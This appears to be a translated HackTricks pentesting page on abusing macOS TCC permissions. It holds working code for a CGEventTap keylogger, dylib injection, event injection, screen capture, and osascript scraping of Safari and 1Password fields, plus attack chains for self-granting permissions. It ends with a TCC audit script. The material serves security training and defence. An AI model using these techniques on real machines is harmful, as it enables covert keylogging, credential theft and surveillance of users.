# <span class="translation-source-anchor" id="macos-input-monitoring-screen-capture--accessibility-abuse"></span>macOS 输入监控、屏幕捕获与辅助功能滥用

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>概述

三个相关的 TCC 服务控制应用如何观察和交互用户的桌面会话：

| TCC 服务 | 权限 | 能力 |
|---|---|---|
| `kTCCServiceListenEvent` | **输入监控** | 读取系统范围内的所有键盘和鼠标事件（键盘记录） |
| `kTCCServicePostEvent` | **输入注入** | 注入模拟的键盘和鼠标事件 |
| `kTCCServiceScreenCapture` | **屏幕捕获** | 读取显示缓冲区、截屏、录制屏幕 |
| `kTCCServiceAccessibility` | **辅助功能** | 通过 AXUIElement API 控制其他应用并读取 UI 元素 |

这些权限是 macOS 上**最危险的组合**——它们结合起来可以实现：
- 记录每一次按键（密码、消息、信用卡信息）
- 录制所有可见内容
- 注入模拟输入（点击按钮、批准对话框）
- 实现相当于实际接触设备的完整 GUI 控制

---

## <span class="translation-source-anchor" id="input-monitoring-ktccservicelistenevent"></span>输入监控（kTCCServiceListenEvent）

### <span class="translation-source-anchor" id="how-it-works"></span>工作原理

macOS 使用 **`CGEventTap` API**，允许进程拦截来自 Quartz 事件系统的输入事件。拥有 ListenEvent 权限的进程可以创建事件挂钩，在事件到达目标应用之前或之后接收**每一个键盘和鼠标事件**。<sup>[[1]](#references)</sup>

```objc
// Create an event tap that captures all key-down events
CGEventMask mask = CGEventMaskBit(kCGEventKeyDown) | CGEventMaskBit(kCGEventFlagsChanged);

CFMachPortRef tap = CGEventTapCreate(
    kCGSessionEventTap,        // Tap at the session level (all apps)
    kCGHeadInsertEventTap,     // Insert before the event reaches the app
    kCGEventTapOptionListenOnly, // Listen only (don't modify events)
    mask,
    eventCallback,             // Callback receives every matching event
    NULL
);

// The callback receives every keyDown in the entire session:
CGEventRef eventCallback(CGEventTapProxy proxy, CGEventType type,
                         CGEventRef event, void *userInfo) {
    UniChar chars[4];
    UniCharCount len;
    CGEventKeyboardGetUnicodeString(event, 4, &len, chars);
    // chars now contains what the user typed
    return event;
}
```

### <span class="translation-source-anchor" id="finding-entitled-binaries"></span>查找拥有权限的二进制文件

```bash
# Find processes with input monitoring TCC grants
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client, auth_value FROM access WHERE service='kTCCServiceListenEvent';"

# System-level grants
sudo sqlite3 /Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client, auth_value FROM access WHERE service='kTCCServiceListenEvent';"
```

### <span class="translation-source-anchor" id="attack-keylogging-via-code-injection"></span>攻击：通过代码注入进行键盘记录

如果具有 ListenEvent 权限的二进制文件还**禁用了库验证**或**允许使用 DYLD 环境变量**，攻击者就可以注入一个注册 CGEventTap 的动态库：

```bash
# Check if the target allows code injection
codesign -d --entitlements - /path/to/input-monitor-app 2>&1 | \
  grep -E "allow-dyld|disable-library-validation"

# If both are present, inject a keylogger dylib:
DYLD_INSERT_LIBRARIES=/tmp/keylogger.dylib /path/to/input-monitor-app
```

注入的动态库会继承目标程序的 ListenEvent TCC 授权，并捕获所有按键输入。

### <span class="translation-source-anchor" id="attack-credential-harvesting"></span>攻击：窃取凭据

复杂的键盘记录器可以将按键输入与当前活动的应用程序关联起来：

```objc
// Get the frontmost application to contextualize keystrokes
NSRunningApplication *frontApp = [[NSWorkspace sharedWorkspace] frontmostApplication];
NSString *appName = frontApp.localizedName;

// If appName is "Safari" or "Chrome" and the URL bar contains a login page,
// the next typed sequence is likely a password
```

---

## <span class="translation-source-anchor" id="input-injection-ktccservicepostevent"></span>输入注入（kTCCServicePostEvent）

### <span class="translation-source-anchor" id="how-it-works-1"></span>工作原理

PostEvent 权限允许使用 **`kCGEventTapOptionDefault`** 创建事件监听点（可修改或注入事件），而不是使用 ListenOnly。<sup>[[1]](#references)</sup>这使得攻击者能够：

```objc
// Inject a keystroke
CGEventRef keyDown = CGEventCreateKeyboardEvent(NULL, kVK_Return, true);
CGEventRef keyUp = CGEventCreateKeyboardEvent(NULL, kVK_Return, false);
CGEventPost(kCGSessionEventTap, keyDown);
CGEventPost(kCGSessionEventTap, keyUp);

// Inject a mouse click at coordinates
CGEventRef click = CGEventCreateMouseEvent(NULL, kCGEventLeftMouseDown,
                                           CGPointMake(100, 200),
                                           kCGMouseButtonLeft);
CGEventPost(kCGSessionEventTap, click);
```

### <span class="translation-source-anchor" id="attack-automated-tcc-prompt-approval"></span>攻击：自动批准 TCC 提示

借助 PostEvent，攻击者可以**模拟点击“允许”** 来响应 TCC 权限对话框：

```bash
# Using cliclick (if available) or direct CGEvent injection:
# 1. Trigger a TCC prompt for the malware
# 2. Wait for the dialog to appear
# 3. Inject a mouse click on the "Allow" button coordinates
# 4. Malware now has the requested permission
```

---

## <span class="translation-source-anchor" id="screen-capture-ktccservicescreencapture"></span>屏幕捕获（kTCCServiceScreenCapture）

### <span class="translation-source-anchor" id="how-it-works-2"></span>工作原理

屏幕捕获权限允许使用以下方式读取显示缓冲区：
- **`CGWindowListCreateImage`** — 捕获任意窗口或整个屏幕
- **`ScreenCaptureKit`**（macOS 12.3 及更高版本）— 用于流式传输屏幕内容的现代 API<sup>[[3]](#references)</sup>
- **`CGDisplayStream`** — 硬件加速屏幕捕获

```objc
// Capture the entire main display
CGImageRef screenshot = CGWindowListCreateImage(
    CGRectInfinite,
    kCGWindowListOptionOnScreenOnly,
    kCGNullWindowID,
    kCGWindowImageDefault
);
// screenshot contains everything visible on screen
```

### <span class="translation-source-anchor" id="finding-screen-capture-clients"></span>查找屏幕捕获客户端

```bash
# TCC database query
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client, auth_value FROM access WHERE service='kTCCServiceScreenCapture';"

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path FROM executables WHERE tccPermsStr LIKE '%kTCCServiceScreenCapture%';"
```

### <span class="translation-source-anchor" id="attack-credential-capture-via-ocr"></span>攻击：通过 OCR 捕获凭据

被注入的屏幕捕获进程可以定期截取画面，并使用 OCR 提取密码：

```bash
# Basic screen capture from a process with the TCC grant
screencapture -x /tmp/screen.png

# Capture a specific window (by window ID)
screencapture -x -l <windowID> /tmp/window.png
```

> [!WARNING]
> 从 **macOS Sonoma** 开始，屏幕捕获会在菜单栏中显示一个**持续指示标记**。在较旧版本中，屏幕录制可能完全不会显示提示。不过，用户仍可能察觉不到仅捕获单帧画面的短暂操作。

### <span class="translation-source-anchor" id="attack-session-recording"></span>攻击：会话录制

持续录制屏幕可以完整回放用户的会话：

```objc
// Using ScreenCaptureKit for streaming capture (macOS 12.3+)
// This captures frames continuously with minimal CPU impact
SCStreamConfiguration *config = [[SCStreamConfiguration alloc] init];
config.width = 1920;
config.height = 1080;
config.minimumFrameInterval = CMTimeMake(1, 5); // 5 FPS
// Stream captures everything: passwords, documents, private messages
```

---

## <span class="translation-source-anchor" id="accessibility-ktccserviceaccessibility"></span>辅助功能（kTCCServiceAccessibility）

### <span class="translation-source-anchor" id="how-it-works-3"></span>工作原理

辅助功能访问权限可通过 **AXUIElement API** 控制其他应用程序。<sup>[[2]](#references)</sup>具有辅助功能权限的进程可以：

1. **读取**任何应用程序中的任何 UI 元素（文本字段、标签、按钮、菜单）
2. **点击**按钮并与控件交互
3. 在任何文本字段中**输入**文本
4. **浏览**菜单和对话框
5. 从任何正在运行的应用程序中**抓取**显示的数据

```objc
// Get the frontmost application
AXUIElementRef app = AXUIElementCreateApplication(pid);

// Get its windows
CFArrayRef windows;
AXUIElementCopyAttributeValue(app, kAXWindowsAttribute, (CFTypeRef *)&windows);

// Read a text field's value
AXUIElementRef textField = /* find the text field */;
CFTypeRef value;
AXUIElementCopyAttributeValue(textField, kAXValueAttribute, &value);
// value contains whatever text is displayed in the field
```

### <span class="translation-source-anchor" id="attack-self-granting-tcc-permissions"></span>攻击：自行授予 TCC 权限

最危险的辅助功能滥用方式是**浏览系统设置，为自己的恶意软件授予额外权限**。<sup>[[4]](#references)</sup>

```bash
# Using osascript with accessibility access:
# Navigate to Privacy & Security > Full Disk Access
osascript -e '
tell application "System Settings"
    activate
    delay 1
end tell
tell application "System Events"
    tell process "System Settings"
        -- Navigate to Privacy & Security
        -- Click the lock to authenticate
        -- Toggle on Full Disk Access for the malware
    end tell
end tell'
```

### <span class="translation-source-anchor" id="attack-cross-application-data-scraping"></span>攻击：跨应用程序数据抓取

```bash
# Read data from any application's UI
osascript -e 'tell application "System Events" to get value of text field 1 of window 1 of process "Safari"'

# Get all visible window titles
osascript -e 'tell application "System Events" to get name of every window of every process whose visible is true'

# Scrape password manager display (if unlocked and visible)
osascript -e 'tell application "System Events" to get value of every text field of window 1 of process "1Password"'
```

### <span class="translation-source-anchor" id="attack-automated-user-actions"></span>攻击：自动化用户操作

```bash
# Click a specific UI element
osascript -e '
tell application "System Events"
    tell process "Finder"
        click button "Allow" of window 1
    end tell
end tell'

# Type text into focused field
osascript -e 'tell application "System Events" to keystroke "malicious command"'
osascript -e 'tell application "System Events" to key code 36' -- Press Enter
```

---

## <span class="translation-source-anchor" id="attack-chains"></span>攻击链

### <span class="translation-source-anchor" id="chain-input-monitoring--screen-capture--complete-surveillance"></span>攻击链：输入监控 + 屏幕捕获 = 全面监控

```
1. Inject into binary with ListenEvent + ScreenCapture
2. CGEventTap captures all keystrokes
3. Periodic screen captures provide visual context
4. Correlate: keystroke timing + active window + screen content
5. Result: passwords, private messages, financial data
```

### <span class="translation-source-anchor" id="chain-accessibility--postevent--full-remote-control"></span>攻击链：辅助功能 + PostEvent = 完全远程控制

```
1. Inject into binary with Accessibility + PostEvent
2. Use AXUIElement to read current screen state
3. Use CGEventPost to inject keystrokes and clicks
4. Navigate System Settings to grant more permissions
5. Open Terminal, type commands as if the user did it
6. Result: equivalent to physical keyboard/mouse access
```

### <span class="translation-source-anchor" id="chain-accessibility--self-grant-cameramic--surveillance"></span>攻击链：辅助功能 → 自行授予摄像头/麦克风权限 → 监控

```
1. Start with only Accessibility permission
2. Open System Settings > Privacy & Security > Camera
3. Use accessibility API to toggle camera access for malware
4. Repeat for Microphone, Screen Recording, Full Disk Access
5. Malware now has full surveillance capabilities
6. Result: one TCC permission escalates to total control
```

---

## <span class="translation-source-anchor" id="detection--enumeration"></span>检测与枚举

```bash
#!/bin/bash
echo "=== TCC Input/Screen/Accessibility Audit ==="

for db in "$HOME/Library/Application Support/com.apple.TCC/TCC.db" "/Library/Application Support/com.apple.TCC/TCC.db"; do
  echo -e "\n[*] Database: $db"
  for svc in kTCCServiceListenEvent kTCCServicePostEvent kTCCServiceScreenCapture kTCCServiceAccessibility; do
    echo "  $svc:"
    sqlite3 "$db" "SELECT '    ' || client || ' (auth=' || auth_value || ')' FROM access WHERE service='$svc' AND auth_value=2;" 2>/dev/null
  done
done

echo -e "\n[*] Processes with injectable + input monitoring:"
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE tccPermsStr LIKE '%kTCCServiceListenEvent%'
  AND (noLibVal=1 OR allowDyldEnv=1);" 2>/dev/null
```

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Apple 开发者 — 事件点击](https://developer.apple.com/documentation/coregraphics/quartz_event_services)
- [2] [Apple 开发者 — 辅助功能 API](https://developer.apple.com/documentation/applicationservices/axuielement_h)
- [3] [Apple 开发者 — ScreenCaptureKit](https://developer.apple.com/documentation/screencapturekit)
- [4] [Objective-See — macOS 上的合成事件与用户界面安全](https://objective-see.org/blog/blog_0x36.html)

{{#include ../../../banners/hacktricks-training.md}}
